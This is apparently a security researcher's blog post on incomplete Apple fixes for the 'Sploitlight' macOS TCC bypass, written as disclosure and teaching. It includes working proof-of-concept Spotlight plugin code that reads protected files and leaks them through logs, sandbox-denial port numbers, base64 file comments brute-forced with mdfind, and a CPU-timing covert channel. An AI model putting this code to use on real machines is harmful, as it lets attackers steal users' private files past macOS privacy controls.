# Variant analysis for Sploitlight
For this blogpost I'd like to discuss assessing fixes of vulnerabilities, and how those fixes might be incomplete.  
We will be discussing several topics today - macOS TCC, side-channel attacks and logic bugs.

## Background - Sploitlight
The macOS `TCC` is a mechanism that protects access to private files. I have discussed that in length [before](https://github.com/yo-yo-yo-jbo/macos_tcc/) and have found many TCC bypasses in the past.  
One of my findings in 2025 was nicknamed "Sploitlight", and it's extremely simple - the macOS Spotlight (which is a file indexing service) allows plugins to be loaded just by dropping them in a specific folder.  
Those plugins are heavily [sandboxed](https://github.com/yo-yo-yo-jbo/macos_sandbox/) - they cannot write to any files, they cannot do network connections and so on. However, they are also privileged - they export a function (`GetMetadataForFile`) that gets a file path and can arbitrarily read it - bypassing all TCC restrictions!  
That is possible due to the running process (`mdworker`) having special Entitlements that in essence whitelist it - I've discussed those things in the past.  
My point was always the same - if you can read arbitrary file contents, it's game over - you will always find a way to leak those bytes out, even if the process is heavily restricted.  
In my first "Sploitlight" variant, I have simply decided to leak data using the standard [NSLog](https://developer.apple.com/documentation/foundation/nslog):

```objective-c
Boolean GetMetadataForFile(void *thisInterface, CFMutableDictionaryRef attributes, CFStringRef contentTypeUTI, CFStringRef pathToFile)
{
    // Get file size
    NSString *filePath = (__bridge NSString *)pathToFile;
    NSFileHandle* handle = [NSFileHandle fileHandleForReadingAtPath:filePath];
    NSUInteger fileSize = [handle seekToEndOfFile];
    [handle seekToFileOffset:0];
    NSLog(@"POC: file %@ has size: %lu", pathToFile, (unsigned long)fileSize);

    // Read file in chunks
    const NSInteger CHUNK_SIZE = 40;
    NSInteger offset = 0;
    while (YES) {
        @autoreleasepool {
            NSData* data = [handle readDataOfLength:CHUNK_SIZE];
            if ([data length] == 0) {
                break;
            }
            const char* bytes = (const char*)[data bytes];
            NSUInteger capacity = [data length] * 2;
            NSMutableString *sbuf = [NSMutableString stringWithCapacity:capacity];
            for (NSInteger i = 0; i < [data length]; i++)
            {
                [sbuf appendFormat:@"%02X", (unsigned int)(NSUInteger)bytes[i]];
            }
            NSLog(@"POC: file %@ leak at offset %lu: %@", pathToFile, offset, sbuf);
            offset += [data length];
        }
    }

    // Free handle and return
    [handle closeFile];
    return true;
}
```

The findings were presented [in a blogpost](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/) as well as in the [ObjectiveByTheSea conference](https://www.youtube.com/watch?v=xLKaxQJcmc4). In that time I also hinted the fix wasn't good enough.

## The fix and the bypass
Apple has assigned the bug [CVE-2025-31199](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2025-31199) and fixed it.  
Apparently, their fix was simple - prohibiting using the `NSLog` by Spotlight plugins.  
As I noted in the conference talk (and in my correspondence with Apple) - this is not enough, and there are plenty of other ways to leak data out.  
One funny way (which I reported as "Sploitlight2" and got assigned [CVE-2025-43409](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2025-43409)) is *still leaking data using the logs*.  
However, instead of my plugin doing it - I let the kernel itself do it, abusing the sandboxing rules themselves!  

```objective-c
void openSocket(uint8_t byte) {
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        NSLog(@"Failed to create socket");
        return;
    }

    struct sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(1000+byte);
    if (inet_pton(AF_INET, "8.8.8.8", &serv_addr.sin_addr) <= 0) {
        NSLog(@"Invalid address");
        close(sockfd);
        return;
    }

    connect(sockfd, (struct sockaddr *)&serv_addr, sizeof(serv_addr));
    close(sockfd);
}

Boolean GetMetadataForFile(void *thisInterface, CFMutableDictionaryRef attributes, CFStringRef contentTypeUTI, CFStringRef pathToFile)
{
    // Open file
    NSString *filePath = (__bridge NSString *)pathToFile;
    NSFileHandle* handle = [NSFileHandle fileHandleForReadingAtPath:filePath];

    while (true)
    {
        NSData *byteData = [handle readDataOfLength:1];
        if ([byteData length] == 0) {
            break; // EOF
        }

        uint8_t byte;
        [byteData getBytes:&byte length:1];
        openSocket(byte);
    }

    // Free handle and return
    [handle closeFile];
    return true;
}
```

Here what we do is read the file byte-by-byte and leaking each byte by trying to open a socket (and failing purposely).  
Let's say we want to leak the byte `0xAB`. We call `openSocket` and trying to open a socket to `8.8.8.8:1171` (because we add `1000` to the port number).  
This fails due to the sandboxing rules I've mentioned - but interestingly, the kernel writes the output in a way that leaks the port!  
In our example, byte `0xAB` turned into port `1171`, and then the kernel writes:

```
Sandbox: mdworker(46401) deny(1) network-outbound remote:*1171
```

This lets us fetch the byte from the log of course.

## Sploitlight3 - the quest for more leaks
A day after Sploitlight2 was patched, I've decided to test and see what Apple have done - indeed, the logs from `mdworker` simply disappeared!  
So, I had to come up with a new strategy.

### Leaking via attributes
Thinking about it methodically - Apple might decide to do something crazy like limiting the number of CPU cycles `mdworker` spends etc. - this is a neverending game.  
While I am having fun playing, there is one thing Apple must allow - it must allow setting different indexing properties to arbitrary files - that's the entire point of those Spotlight plugins!  
Ultimately, those Spotlight plugins are meant to set properties to files (e.g. author, comments etc.).  
Well, here's my ultimate solution, which I submitted as "Sploitlight3":

```objective-c
Boolean GetMetadataForFile(void *thisInterface,
                           NSMutableDictionary *attributes,
                           CFStringRef contentTypeUTI,
                           CFStringRef pathToFile)
{
    @autoreleasepool {
        NSString *path = (__bridge NSString *)pathToFile;
        NSData *data = [NSData dataWithContentsOfFile:path];
        if (!data) {
            return false;
        }

        // Base64 encode file
        NSString *base64String = [data base64EncodedStringWithOptions:0];
        if (!base64String) {
            return false;
        }


        // Set the comment field
        NSString* prop = [@"Sploitlight3:" stringByAppendingString:base64String];
        [attributes setObject:prop forKey:(NSString *)kMDItemComment];prop;
        return true;
    }
}
```

That's the entire thing - we read the file contents, we base64-encode it and then we set it as the `kMDItemComment` property (the comment for the file).  
At this point the file's contents are leaked via its metadata!  

```
jbo@McJbo ~ % mdls ~/Downloads/test.epub
_kMDItemDisplayNameWithExtensions  = "test.epub"
kMDItemComment                     = "Sploitlight3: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"
kMDItemContentCreationDate         = 2025-11-05 02:13:36 +0000
kMDItemContentCreationDate_Ranking = 2025-11-05 00:00:00 +0000
kMDItemContentModificationDate     = 2025-11-05 02:13:36 +0000
kMDItemContentType                 = "org.idpf.epub-container"
kMDItemContentTypeTree             = (
    "org.idpf.epub-container",
    "public.data",
    "public.item",
    "public.composite-content",
    "public.content"
)
kMDItemDateAdded                   = 2025-11-05 02:44:42 +0000
kMDItemDisplayName                 = "test.epub"
kMDItemDocumentIdentifier          = 0
kMDItemFSContentChangeDate         = 2025-11-05 02:13:36 +0000
kMDItemFSCreationDate              = 2025-11-05 02:13:36 +0000
kMDItemFSCreatorCode               = ""
kMDItemFSFinderFlags               = 0
kMDItemFSHasCustomIcon             = (null)
kMDItemFSInvisible                 = 0
kMDItemFSIsExtensionHidden         = 0
kMDItemFSIsStationery              = (null)
kMDItemFSLabel                     = 0
kMDItemFSName                      = "test.epub"
kMDItemFSNodeCount                 = (null)
kMDItemFSOwnerGroupID              = 20
kMDItemFSOwnerUserID               = 501
kMDItemFSSize                      = 2303
kMDItemFSTypeCode                  = ""
kMDItemInterestingDate_Ranking     = 2025-11-05 00:00:00 +0000
kMDItemKind                        = "Electronic Publication (EPUB)"
kMDItemLogicalSize                 = 2303
kMDItemPhysicalSize                = 4096
```

Obviously this looks like cheating - how was I able to run `mdls`? You'rw absolutely right - the way to do that goeas through `mdfind`.  
The `mdfind` utility is the commandline for Spotlight, and lets you search for arbitrary contents and even perform complex queries. Well:

```
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:*"'
/Users/jbo/Downloads/test.epub
```

This let me only discover the file path - how do I get the contents? Using bruteforce:

```
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:A*"'
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:B*"'
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:C*"'
...
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:T*"'
jbo@McJbo ~ % mdfind 'kMDItemComment == "Sploitlight3:U*"'
/Users/jbo/Downloads/test.epub
```

Now I know the first base64-encoded digit is `U`. Of course - you do not have to do this manually, and while in a first glance this might look impractical - it is very practical.  
You see, unlike normal bruteforce, here you need `64` attempts per base64 character. This is not a lot - to read 1MB you will need at most `1024*1024*64` attempts, which is `67108864`. It's not a lot for a script.  
If you're into cryptography and it reminds you of [padding oracle attacks](https://en.wikipedia.org/wiki/Padding_oracle_attack) then it's no coincidence - it has the same principal (specifically, of when a bruteforce is not really a bruteforce). I hope that makes sense!

### Leaking via CPU time
After contacting Apple regarding this new idea of leaking the data via attributes, they replied with a question: does it work on [AArch64](https://en.wikipedia.org/wiki/AArch64), with [macOS Tahoe](https://en.wikipedia.org/wiki/MacOS_Tahoe)?  
I honestly didn't know (I tested my attack on Intel only until that point), and decided to check it out.  
Surprisingly, it didn't work! What I figured they were doing is not accepting attributes from [UTIs](https://en.wikipedia.org/wiki/Uniform_Type_Identifier) that are already handled by the builtin System Spotlight plugins.  
Interestingly, I could still run arbitrary code, but it's heavily sandboxed and won't set attributes...  
So, one interesting thing you can do is leaking bytes out using CPU spikes. Here's some C code that demonstrates this:

```c
void leakSingleBit(uint8_t bit)
{
    // Grind CPU on high and sleep on low
    struct timespec ts;
    int base;

    if (bit)
    {
        clock_gettime(CLOCK_MONOTONIC, &ts);
        base = ts.tv_sec;
        while (ts.tv_sec - base < 1)
        {
            clock_gettime(CLOCK_MONOTONIC, &ts);
        }
    }
    else
    {
        sleep(1);
    }
}

void leakSingleByte(uint8_t byte)
{
    // Leak bit-by-bit
    for (int i = 0; i < 8; i++)
    {
        leakSingleBit(byte & 1);
        byte >>= 1;
    }
}
```

As you can see - every second I leak a bit by either grinding CPU (representing the value `1`) or sleeping (representing the value `0`).  
On macOS, measuring CPU time of an arbitrary process is quite straightforward:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <libproc.h>
#include <inttypes.h>
#include <time.h>

void measure(pid_t pid)
{
    struct proc_taskinfo info = { 0 };
    int status = 0;
    uint64_t cpu_time = 0;
    uint64_t last = 0;

    // Measure forever (or while the target process is alive)
    for (;;)
    {
        // Get info
        status = proc_pidinfo(pid, PROC_PIDTASKINFO, 0, &info, sizeof(info));
        if (sizeof(info) != status)
        {
            goto cleanup;
        }
       
        // Calculate CPU time
        cpu_time = info.pti_total_user + info.pti_total_system;

        // Print out and update diff
        printf("%" PRIu64 "\n", cpu_time - last);
        last = cpu_time;
    }

cleanup:

    // Finish
    return;
}
```

When running the leaking program to leak the byte `0xAB`, you'll get a graph for the measurement:
![Leaking bits over CPU](cpu_leak.png)

Each second I heuristically check if there's a "CPU grind" (can come up with different metrics here) - we leak `11010101`.  
Since we leak from the LSB - we need to reverse it and convert to a byte: `10101011` = `0xAB`.  
Of course, we have two problems:
1. This is quite slow. We can probably compress more data, work on better resolutions than 1 second etc. but it requires more work.
2. Clock synchronization between the measuring part and the leaker. This can be done via "start of leak" signal, similarly to what signaling protocols do.

Well, I've decided to use "time slicing":
1. Let us define "timeslice" to be 1 second.
2. Each bit can be high (full CPU grind) or low (medium CPU grind). You can achieve medium CPU grind by inserting "microsleeps" during CPU busy-waits.
3. After each bit I sleep for a whole timeslice - this leaks a delta of zero essentially.
4. When starting to leak, I transmit a short but secret byte for synchronization between leaker and measuring process - I chose the byte `0xAA` which is `10101010`.

With this time-slicing approach I end up leaking data (painfully, half a bit per second).  
However, an attacker has an advantage here - they can leak slowly, as well as leak partial parts of file contents each time (by modifying the Spotlight plugin binary).  
I put all my code under the [leaker](leaker) directory - note it's just a proof of concept.

## How should Apple ultimately fix this?
I see two options for Apple to fix those bugs:
1. Enforce that Spotlight importers must be properly signed and notarized.
2. Add a TCC prompt when registering a new Spotlight importer.

There are disadvantages to each approach - (1) might have backwards compatability issues, and (2) requires more annoying user interactions.  
However, I do not see an easy way out of this - everything else might be ultimately bypassed.

## Summary
This blogpost did not have crazy bitflips or anything like that, but it shows you the *mindset* in approaching security bug fixes.  
I also tried demonstrating how knowledge from one area (cryptography) can apply to completely unrelated areas.

Stay tuned!

Jonathan Bar Or
